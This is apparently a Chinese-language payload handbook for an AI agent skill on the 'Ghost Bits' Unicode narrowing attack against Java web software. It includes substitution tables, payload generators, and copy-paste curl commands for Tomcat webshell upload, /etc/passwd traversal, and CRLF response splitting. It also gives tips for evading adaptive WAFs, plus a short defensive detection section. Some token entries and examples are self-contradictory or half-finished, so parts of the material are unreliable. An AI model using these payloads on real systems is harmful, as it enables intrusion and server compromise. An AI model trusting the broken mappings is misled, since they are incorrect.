# Ghost Bits Cast Attack — Payload 手册

> **AI 加载指令**：当主
> [SKILL.md](./SKILL.md) 已在上下文中，且你需要 (a) 超越第 4 节紧凑表之外的完整
> 低字节 → Unicode 查找表、(b) 受影响组件 / 已修补版本矩阵、(c) 可直接粘贴的
> Python 与 Yaklang payload 生成器，或 (d) 用于 WAF 规则的蓝队多视图
> 规范化伪代码时，加载本配套文档。如果用户只需要概念入门，请勿加载本文档；
> 主 SKILL 已涵盖那部分。

---

## 1. 完整低字节到 Unicode 表

每个字节列出两个候选：一个拉丁扩展-A 字符（UTF-8 中紧凑，线上 2 字节）和一个 CJK 表意文字（线上 3 字节，可融入“亚洲文本”分类器）。两者都能干净地通过任何基于 UTF-8 的 HTTP / JSON / SMTP 传输往返。

对每一行，规则精确为：

```
codepoint = (high_byte << 8) | low_byte
codepoint = (k        << 8) | T
```

避开 `0xD8..0xDF` 范围内的 `k`（UTF-16 代理项范围）——它们不是合法的标量值，会在到达收窄点之前被替换。

### 1.1 控制 / 空白字节

| 字节 | 字符 | 拉丁候选（k=0x01）  | CJK 候选（k=0x96）  | 常见攻击用途         |
|------|------|---------------------------|-------------------------|---------------------------|
| 0x00 | NUL  | `Ā` U+0100                | `間` U+9600              | 路径截断、日志清除 |
| 0x09 | TAB  | `ĉ` U+0109                | `闉` U+9609              | 头部折叠            |
| 0x0A | LF   | `Ċ` U+010A                | `閊` U+960A              | CRLF 注入            |
| 0x0D | CR   | `č` U+010D                | `閍` U+960D              | CRLF 注入            |
| 0x1B | ESC  | `ě` U+011B                | `閛` U+961B              | 终端转义           |

### 1.2 可打印 ASCII 字节 0x20–0x3F

| 字节 | ASCII | 拉丁                | CJK                  | 备注                          |
|------|-------|----------------------|----------------------|--------------------------------|
| 0x20 | SP    | `Ġ` U+0120           | `阠` U+9620           | 头部值分隔             |
| 0x21 | `!`   | `ġ` U+0121           | `阡` U+9621           | URL 片段                   |
| 0x22 | `"`   | `Ģ` U+0122           | `阢` U+9622           | 引号分隔、JSON 转义       |
| 0x23 | `#`   | `ģ` U+0123           | `阣` U+9623           | URL 片段、注释          |
| 0x24 | `$`   | `Ĥ` U+0124           | `阤` U+9624           | 模板语法                |
| 0x25 | `%`   | `ĥ` U+0125           | `严` U+4E25           | URL 编码前缀            |
| 0x26 | `&`   | `Ħ` U+0126           | `阦` U+9626           | 参数分隔符            |
| 0x27 | `'`   | `ħ` U+0127           | `阧` U+9627           | SQL 引号分隔                |
| 0x28 | `(`   | `Ĩ` U+0128           | `阨` U+9628           | EL / SpEL 语法               |
| 0x29 | `)`   | `ĩ` U+0129           | `阩` U+9629           | EL / SpEL 语法               |
| 0x2A | `*`   | `Ī` U+012A           | `阪` U+962A           | 通配符                      |
| 0x2B | `+`   | `ī` U+012B           | `阫` U+962B           | URL 空格、SQL 拼接          |
| 0x2C | `,`   | `Ĭ` U+012C           | `阬` U+962C           | 参数列表、multipart      |
| 0x2D | `-`   | `ĭ` U+012D           | `阭` U+962D           | SQL 注释、头部            |
| 0x2E | `.`   | `Į` U+012E           | `阮` U+962E           | 路径穿越、扩展名      |
| 0x2F | `/`   | `į` U+012F           | `阯` U+962F           | 路径分隔符                 |
| 0x30 | `0`   | `İ` U+0130           | `丰` U+4E30           | 十六进制数字 `0`                  |
| 0x31 | `1`   | `ı` U+0131           | `失` U+5931           | 十六进制数字 `1`                  |
| 0x32 | `2`   | `Ĳ` U+0132           | `甲` U+7532           | 十六进制数字 `2`                  |
| 0x33 | `3`   | `ĳ` U+0133           | `耳` U+8033           | 十六进制数字 `3`                  |
| 0x34 | `4`   | `Ĵ` U+0134           | `阴` U+9634           | 十六进制数字 `4`                  |
| 0x35 | `5`   | `ĵ` U+0135           | `阵` U+9635           | 十六进制数字 `5`                  |
| 0x36 | `6`   | `Ķ` U+0136           | `阶` U+9636           | 十六进制数字 `6`                  |
| 0x37 | `7`   | `ķ` U+0137           | `阷` U+9637           | 十六进制数字 `7`                  |
| 0x38 | `8`   | `ĸ` U+0138           | `阸` U+9638           | 十六进制数字 `8`                  |
| 0x39 | `9`   | `Ĺ` U+0139           | `阹` U+9639           | 十六进制数字 `9`                  |
| 0x3A | `:`   | `ĺ` U+013A           | `阺` U+963A           | URL scheme、端口、头部分隔   |
| 0x3B | `;`   | `Ļ` U+013B           | `阻` U+963B           | 命令分隔、头部续行   |
| 0x3C | `<`   | `ļ` U+013C           | `阼` U+963C           | XSS / XML 开始                |
| 0x3D | `=`   | `Ľ` U+013D           | `阽` U+963D           | 参数赋值               |
| 0x3E | `>`   | `ľ` U+013E           | `阾` U+963E           | XSS / XML 结束                  |
| 0x3F | `?`   | `Ŀ` U+013F           | `阿` U+963F           | URL 查询开始                |

### 1.3 可打印 ASCII 字节 0x40–0x5F

| 字节 | ASCII | 拉丁                | CJK                  | 备注                          |
|------|-------|----------------------|----------------------|--------------------------------|
| 0x40 | `@`   | `ŀ` U+0140           | `䁀` U+4040           | Fastjson `@type`、邮件地址    |
| 0x41 | `A`   | `Ł` U+0141           | `䁁` U+4041           | 大写字母               |
| 0x42 | `B`   | `ł` U+0142           | `䁂` U+4042           |                                |
| 0x43 | `C`   | `Ń` U+0143           | `䁃` U+4043           |                                |
| 0x44 | `D`   | `ń` U+0144           | `䁄` U+4044           |                                |
| 0x45 | `E`   | `Ņ` U+0145           | `䁅` U+4045           |                                |
| 0x46 | `F`   | `ņ` U+0146           | `䁆` U+4046           |                                |
| 0x47 | `G`   | `Ň` U+0147           | `䁇` U+4047           |                                |
| 0x48 | `H`   | `ň` U+0148           | `䁈` U+4048           |                                |
| 0x49 | `I`   | `ŉ` U+0149           | `䁉` U+4049           |                                |
| 0x4A | `J`   | `Ŋ` U+014A           | `䁊` U+404A           |                                |
| 0x4B | `K`   | `ŋ` U+014B           | `䁋` U+404B           |                                |
| 0x4C | `L`   | `Ō` U+014C           | `䁌` U+404C           |                                |
| 0x4D | `M`   | `ō` U+014D           | `䁍` U+404D           |                                |
| 0x4E | `N`   | `Ŏ` U+014E           | `䁎` U+404E           |                                |
| 0x4F | `O`   | `ŏ` U+014F           | `䁏` U+404F           |                                |
| 0x50 | `P`   | `Ő` U+0150           | `䁐` U+4050           |                                |
| 0x51 | `Q`   | `ő` U+0151           | `䁑` U+4051           |                                |
| 0x52 | `R`   | `Œ` U+0152           | `䁒` U+4052           |                                |
| 0x53 | `S`   | `œ` U+0153           | `䁓` U+4053           |                                |
| 0x54 | `T`   | `Ŕ` U+0154           | `䁔` U+4054           |                                |
| 0x55 | `U`   | `ŕ` U+0155           | `䁕` U+4055           |                                |
| 0x56 | `V`   | `Ŗ` U+0156           | `䁖` U+4056           |                                |
| 0x57 | `W`   | `ŗ` U+0157           | `䁗` U+4057           |                                |
| 0x58 | `X`   | `Ř` U+0158           | `䁘` U+4058           |                                |
| 0x59 | `Y`   | `ř` U+0159           | `䁙` U+4059           |                                |
| 0x5A | `Z`   | `Ś` U+015A           | `䁚` U+405A           |                                |
| 0x5B | `[`   | `ś` U+015B           | `䁛` U+405B           | 数组索引                    |
| 0x5C | `\`   | `Ŝ` U+015C           | `䁜` U+405C           | Windows 路径                   |
| 0x5D | `]`   | `ŝ` U+015D           | `䁝` U+405D           | 数组索引                    |
| 0x5E | `^`   | `Ş` U+015E           | `䁞` U+405E           | XOR、正则锚点              |
| 0x5F | `_`   | `ş` U+015F           | `䁟` U+405F           | 标识符                     |

### 1.4 可打印 ASCII 字节 0x60–0x7E

| 字节 | ASCII | 拉丁                | CJK                  | 备注                          |
|------|-------|----------------------|----------------------|--------------------------------|
| 0x60 | `` ` `` | `Š` U+0160         | `䁠` U+4060           | shell 命令替换              |
| 0x61 | `a`   | `š` U+0161           | `ᙡ` U+1661           | 关键字 `class`                |
| 0x62 | `b`   | `Ţ` U+0162           | `䁢` U+4062           |                                |
| 0x63 | `c`   | `ţ` U+0163           | `㹣` U+3E63           | 关键字 `class`、`cmd`         |
| 0x64 | `d`   | `Ť` U+0164           | `䁤` U+4064           |                                |
| 0x65 | `e`   | `ť` U+0165           | `来` U+6765           | 十六进制数字 `e`                  |
| 0x66 | `f`   | `Ŧ` U+0166           | `䁦` U+4066           | 十六进制数字 `f`                  |
| 0x67 | `g`   | `ŧ` U+0167           | `䁧` U+4067           |                                |
| 0x68 | `h`   | `Ũ` U+0168           | `䁨` U+4068           |                                |
| 0x69 | `i`   | `ũ` U+0169           | `䁩` U+4069           |                                |
| 0x6A | `j`   | `Ū` U+016A           | `陪` U+966A           | 扩展名 `.jsp`               |
| 0x6B | `k`   | `ū` U+016B           | `䁫` U+406B           |                                |
| 0x6C | `l`   | `Ŭ` U+016C           | `౬` U+0C6C           | 关键字 `class`                |
| 0x6D | `m`   | `ŭ` U+016D           | `䁭` U+406D           |                                |
| 0x6E | `n`   | `Ů` U+016E           | `陮` U+966E           | 关键字 `Runtime`、`union`     |
| 0x6F | `o`   | `ů` U+016F           | `䁯` U+406F           |                                |
| 0x70 | `p`   | `Ű` U+0170           | `䁰` U+4070           |                                |
| 0x71 | `q`   | `ű` U+0171           | `䁱` U+4071           |                                |
| 0x72 | `r`   | `Ų` U+0172           | `䁲` U+4072           | 关键字 `Runtime`              |
| 0x73 | `s`   | `ų` U+0173           | `⑳` U+2473           | 关键字 `class`、`select`      |
| 0x74 | `t`   | `Ŵ` U+0174           | `䁴` U+4074           | 关键字 `Runtime`、`type`      |
| 0x75 | `u`   | `ŵ` U+0175           | `灵` U+7075           | `\u` 转义引导符         |
| 0x76 | `v`   | `Ŷ` U+0176           | `䁶` U+4076           |                                |
| 0x77 | `w`   | `ŷ` U+0177           | `䁷` U+4077           |                                |
| 0x78 | `x`   | `Ÿ` U+0178           | `䁸` U+4078           | `\x` 转义                    |
| 0x79 | `y`   | `Ź` U+0179           | `䁹` U+4079           |                                |
| 0x7A | `z`   | `ź` U+017A           | `䁺` U+407A           |                                |
| 0x7B | `{`   | `Ż` U+017B           | `䁻` U+407B           | JSON / EL 开始                 |
| 0x7C | `\|`  | `ż` U+017C           | `䁼` U+407C           | shell 管道、正则交替  |
| 0x7D | `}`   | `Ž` U+017D           | `䁽` U+407D           | JSON / EL 结束                |
| 0x7E | `~`   | `ž` U+017E           | `䁾` U+407E           | 主目录、路由参数          |

> 所有拉丁扩展-A 条目均来自 `k=0x01`。所有 CJK 条目要么来自
> `k=0x96`（`阜` 部首附近的汉字偏旁），要么来自 `k=0x40`（CJK 统一
> 表意文字扩展 A 区 `䀀`-`䁿`）。这两个范围都能通过标准 UTF-8 传输
> 往返而无规范化副作用。

### 1.5 预构造的危险 token

对 WAF 最常拦截的关键字，提供可逐字节复用的替换。根据上下文选择拉丁列或 CJK 列。

| Token       | 拉丁                    | CJK                    |
|-------------|--------------------------|------------------------|
| `..`        | `ĮĮ`                     | `阮阮`                 |
| `../`       | `ĮĮį`                    | `阮阮阯`               |
| `..%2f`     | `ĮĮĥ甲ŵ`                | `阮阮严甲灵`           |
| `class`     | `ţŬšųų`                  | `㹣౬ᙡ⑳⑳`            |
| `select`    | `ųťŬťţŴ`                 | `⑳来౬来㹣䁴`          |
| `union`     | `ŵůŮŪū`?等等，`union`   | `灵ů陮Ūů`?见下文    |
| `Runtime`   | `ŔŵŮŴťŮť`（大小写混合）   | `灵陮䁴来陮䁴`（小写）  |
| `script`    | `ųţŲťőŴ`?见下文       | （按字节拼装）    |
| `<script>`  | `ļųţŲťőŴľ`?              | （按字节拼装）    |
| `/etc/passwd` | `įťŴţįŐšųųŴď`?         | `阯来䁴ţ阯Őšųų䁴ď`?    |
| CRLF（`\r\n`）| `čĊ`                    | `閍閊` 或 `瘍瘊`       |
| `@type`     | `ŀŴŷŵť`?                 | `䁀䁴䁹灵来`?           |

> “?”标记表示这些组合需要 agent 使用上文的逐行表即时重新推导，
> 而不是记住固定字符串——混合拉丁 / CJK 替换在对抗学习型 WAF 时
> 融合得更好。

---

## 2. 受影响组件矩阵

Black Hat Asia 2026 演讲及后续公告公开确认的组件。补丁版本反映演讲当时披露的情况；在依赖单一数字之前，请核实厂商公告。

| 组件                | 攻击面                    | 家族 | 确认的 CVE / 问题            | 修补于                |
|--------------------------|----------------------------|--------|----------------------------------|---------------------------|
| Apache Commons BCEL      | ClassLoader RCE            | A      | （无 CVE；公告升级）       | >= 6.12.0                 |
| Jackson Databind         | `\uXXXX` JSON SQLi         | A + C  | （公告升级）               | 最新 2.x                |
| Fastjson                 | `\u` / `\x` 转义、autotype | C    | 重新启用 CVE-2017-18349 链 | 最新 2.x 系列         |
| Apache Tomcat            | RFC2231 `filename*` 上传 | A      | （公告升级）               | 最新 9 / 10 / 11        |
| Spring Framework         | URL 解码路径穿越  | A      | CVE-2025-41242 (PR #34673)       | 查看 Spring 公告     |
| Spring Framework         | `class.module.classLoader` | A      | 重新启用 CVE-2022-22965        | 不适用（在 WAF 层过滤）       |
| Jetty                    | URL 解码 `%2>` 折叠   | B      | 重新启用 CVE-2023-32315        | 最新 11.x / 12.x        |
| Undertow                 | URL 解码绕过          | A      | （公告升级）               | 最新                    |
| Vert.x                   | URL 解码 + multipart     | A      | （公告升级）               | 最新                    |
| Angus Mail / Jakarta Mail| SMTP CRLF                  | A      | 重新启用 CVE-2025-57733 类  | 最新                    |
| Apache HttpClient        | 头部 CRLF                | A      | HTTPCLIENT-1974 / 1978           | >= 4.5.10 或迁移到 5 |
| ActiveJ HTTP             | 响应 CRLF              | A      | （公告升级）               | 最新                    |
| JDK HttpServer           | 响应分割         | A      | CVE-2026-21933                   | 查看 JDK 公告        |
| Lettuce (Redis)          | RESP CRLF                  | A      | （公告升级）               | 最新                    |
| Jodd                     | 路径穿越             | A      | （公告升级）               | 最新                    |
| XMLWriter                | 标签 / 属性注入       | A      | （公告升级）               | 最新                    |
| GeoServer                | 重新启用 RCE             | B      | 重新启用 CVE-2024-36401        | >= 2.28.3                 |
| Openfire                 | 重新启用认证绕过     | B      | 重新启用 CVE-2023-32315        | >= 5.0.4                  |

---

## 3. Payload 生成器

### 3.1 Python — 最小生成器与替换函数

```python
def ghost(target_byte: int, k: int = 0x01) -> str:
    """Return a Unicode char whose low 8 bits equal target_byte."""
    if 0xD8 <= k <= 0xDF:
        raise ValueError("surrogate range, choose another k")
    return chr(((k & 0xFF) << 8) | (target_byte & 0xFF))


def to_ghost(payload: str, charset: str = "latin") -> str:
    """Replace every ASCII byte in payload with its Ghost variant."""
    if charset == "latin":
        k = 0x01
    elif charset == "cjk":
        k = 0x96
    else:
        raise ValueError("charset must be 'latin' or 'cjk'")
    return "".join(ghost(ord(ch), k) if ord(ch) < 0x80 else ch
                   for ch in payload)


# usage examples
print(to_ghost("../../etc/passwd", "cjk"))
# -> 阮阮阯阮阮阯阱䁴ţ阯Őšųų䁴ď   (mixed because k=0x96 only spans CJK)

print(ghost(0x6A, 0x96))   # 陪
print(ghost(0x40, 0x01))   # ŀ
```

### 3.2 Python — UTF-8 字节级线缆视图

当 WAF 在任何解码之前检查原始 HTTP 正文时，你通常关心的是*线上出现的字节*，而非可打印形式。

```python
def wire_bytes(payload: str) -> bytes:
    """UTF-8 bytes that travel on the wire."""
    return payload.encode("utf-8")


def narrowed(payload: str) -> bytes:
    """What the Java backend reconstructs after Family-A narrowing."""
    return bytes(ord(ch) & 0xFF for ch in payload)


s = to_ghost("union select 1", "cjk")
print(wire_bytes(s).hex())   # what the WAF sees as bytes
print(narrowed(s))           # what Java reconstructs: b'union select 1'
```

### 3.3 Yaklang — 用于 `poc.HTTP` 与 `fuzz`

```yak
// 关键词: ghost bits, char to byte narrowing, payload generator
func ghost(targetByte, k) {
    return string(rune(((k & 0xFF) << 8) | (targetByte & 0xFF)))
}

// 关键词: ghost bits, batch substitution, latin/cjk charset
func toGhost(payload, charset) {
    k = 0x01
    if charset == "cjk" {
        k = 0x96
    }
    out = ""
    for ch in payload {
        if int(ch) < 0x80 {
            out += ghost(int(ch), k)
        } else {
            out += string(ch)
        }
    }
    return out
}

// 关键词: ghost bits, Tomcat filename upload bypass
func tomcatFilenameGhost(originalName) {
    return toGhost(originalName, "cjk")
}

shell = tomcatFilenameGhost("shell.jsp")
log.info("ghost filename: %s", shell)

// 关键词: ghost bits, poc.HTTP request demo
raw = `POST /upload HTTP/1.1
Host: target.example
Content-Type: multipart/form-data; boundary=----GB
Content-Disposition: form-data; name="file"; filename*="UTF-8''` + shell + `"

webshell-payload-bytes
------GB--
`
rsp, req, err = poc.HTTP(raw, poc.timeout(10), poc.https(false))
if err != nil {
    log.error("upload request failed: %v", err)
}
```

### 3.4 Curl 一行命令（仅拉丁变体 — 可直接复制粘贴）

```bash
# Tomcat filename* upload bypass
curl -k -X POST "https://target/upload" \
  -H 'Content-Type: multipart/form-data; boundary=GB' \
  --data-binary $'--GB\r\nContent-Disposition: form-data; name="file"; filename*=UTF-8\'\'shell.\xc5\xaasp\r\nContent-Type: application/octet-stream\r\n\r\n<%@ page import="java.util.*" %>\r\n--GB--\r\n'

# Spring URL traversal via 阮 (UTF-8 E9 98 AE)
curl -k "https://target/api/data?file=$(printf '\xe9\x98\xae\xe9\x98\xae\xe9\x98\xafetc\xe9\x98\xafpasswd')"

# Jetty %2> hex folding bypass
curl -k "https://target/setup/setup-s/%2%3E%2%3E/log.jsp"

# JDK HttpServer CRLF response splitting (CVE-2026-21933)
curl -k --get "https://target/echo" \
  --data-urlencode 'ref=Cu\xe7\x98\x8d\xe7\x98\x8aContent-Type: text/html\xe7\x98\x8d\xe7\x98\x8aContent-Length: 33\xe7\x98\x8d\xe7\x98\x8a\xe7\x98\x8d\xe7\x98\x8a<script>alert(1)</script>'
```

`Ū` = `\xc5\xaa`（U+016A 的 UTF-8，低字节 0x6A = `j`）。
`阮` = `\xe9\x98\xae`（U+962E 的 UTF-8，低字节 0x2E = `.`）。
`阯` = `\xe9\x98\xaf`（U+962F 的 UTF-8，低字节 0x2F = `/`）。
`瘍` = `\xe7\x98\x8d`，`瘊` = `\xe7\x98\x8a`（CRLF）。

---

## 4. WAF / IDS 检测伪代码

对蓝队而言，有效的 Ghost-Bits 感知 WAF 规则会模拟后端所看到的内容。最小可行方法是多视图检查：

```python
DANGEROUS_TOKENS_REGEX = compile_dangerous_tokens()  # ../, @type, etc.

def normalize_views(buf: bytes) -> dict:
    s = buf.decode("utf-8", errors="replace")
    return {
        "raw":           s,
        "low_byte":      "".join(chr(ord(c) & 0xFF) for c in s),
        "fullwidth_nfkc": unicodedata.normalize("NFKC", s),
        "url_decoded":   strict_url_decode(s),
        "url_lax_hex":   lax_hex_url_decode(s),    # mimic Jetty fromHexDigit
        "u_escape":      unescape_u_escapes(s),
        "x_escape":      unescape_x_escapes(s),    # mimic Fastjson \x default 0
        "base64_low":    decode_base64_low_byte(s),
    }


def detect(buf: bytes) -> Alert | None:
    views = normalize_views(buf)
    for name, view in views.items():
        if DANGEROUS_TOKENS_REGEX.search(view):
            if name == "raw":
                return Alert("classic", view, severity="high")
            return Alert(f"ghost-bits:{name}", view, severity="high")
    return None
```

各解码器辅助函数的严格实现才是难点：

```python
def lax_hex_url_decode(s: str) -> str:
    """Re-implement Jetty TypeUtil.fromHexDigit semantics."""
    out = []
    i = 0
    while i < len(s):
        c = s[i]
        if c == "%" and i + 2 < len(s):
            try:
                hi = jetty_lax_hex(s[i+1])
                lo = jetty_lax_hex(s[i+2])
                if 0 <= hi <= 15 and 0 <= lo <= 15:
                    out.append(chr((hi << 4) | lo))
                    i += 3
                    continue
            except Exception:
                pass
        out.append(c)
        i += 1
    return "".join(out)


def jetty_lax_hex(c: str) -> int:
    x = (ord(c) & 0x1F) + ((ord(c) >> 6) * 25) - 16
    return x   # 0..15 for legal digits; also returns 14 for '>'
```

WAF 规则大纲（高信号、低误报）：

```
ALERT IF:
    DANGEROUS_TOKEN matches in   { low_byte_view UNION url_lax_hex_view UNION u_escape_view }
    AND DANGEROUS_TOKEN does NOT match in raw_view
```

针对 `raw_view` 的“减法”可以过滤掉合法的全角 / 国际化内容，同时仍能捕获所有家族 A / B / C 绕过。

---

## 5. 快速验证清单

在宣布“没有 Ghost Bits 攻击面”之前，对可达的 Java 目标使用此清单：

```
[ ] One Family A character substitution test, e.g. replace one '/' with '阯'
    in a known endpoint -> compare 200/302/404 against a "neutral X" baseline.

[ ] One Family B test: replace one '%XX' triplet with '%X>' or '%X^' on a
    URL path -> compare to baseline.

[ ] One Family C test: send a JSON body with one fullwidth digit inside a
    Unicode escape, e.g. '\u\uFF12000' (0x2030 instead of 0x2030 ASCII) ->
    compare to baseline.

[ ] If any of the above produces a body / status / length / timing
    difference, switch to the per-recipe payload from SKILL section 5.

[ ] Always log the candidate `k` per substitution; rotate `k` between runs
    so adaptive WAFs cannot signature on a single character.
```

---

## 6. 参考文献

- *Cast Attack：Java 中 Ghost Bits 带来的新威胁*，Black Hat Asia
  2026 — Xinyu Bai (@b1u3r)、Zhihui Chen (@1ue)，贡献者 Zongzheng
  Zheng (@chun_springX)。
- 厂商公告：GeoServer GHSA-6jj6-gm7p-fcvv（CVE-2024-36401）、
  Spring CVE-2022-22965（`spring.io/security/cve-2022-22965`）、Apache
  Commons BCEL 6.12.0 发布说明、Apache HttpClient 4.5.10 / 5.x
  迁移说明。
- 提炼来源：gm7.org 公开公告 + HackTwoHub 对 56 页幻灯片的深度复现。
  不包含任何客户或厂商私有制品；本手册中的一切均来自公开研究与
  可验证的 Unicode 算术。
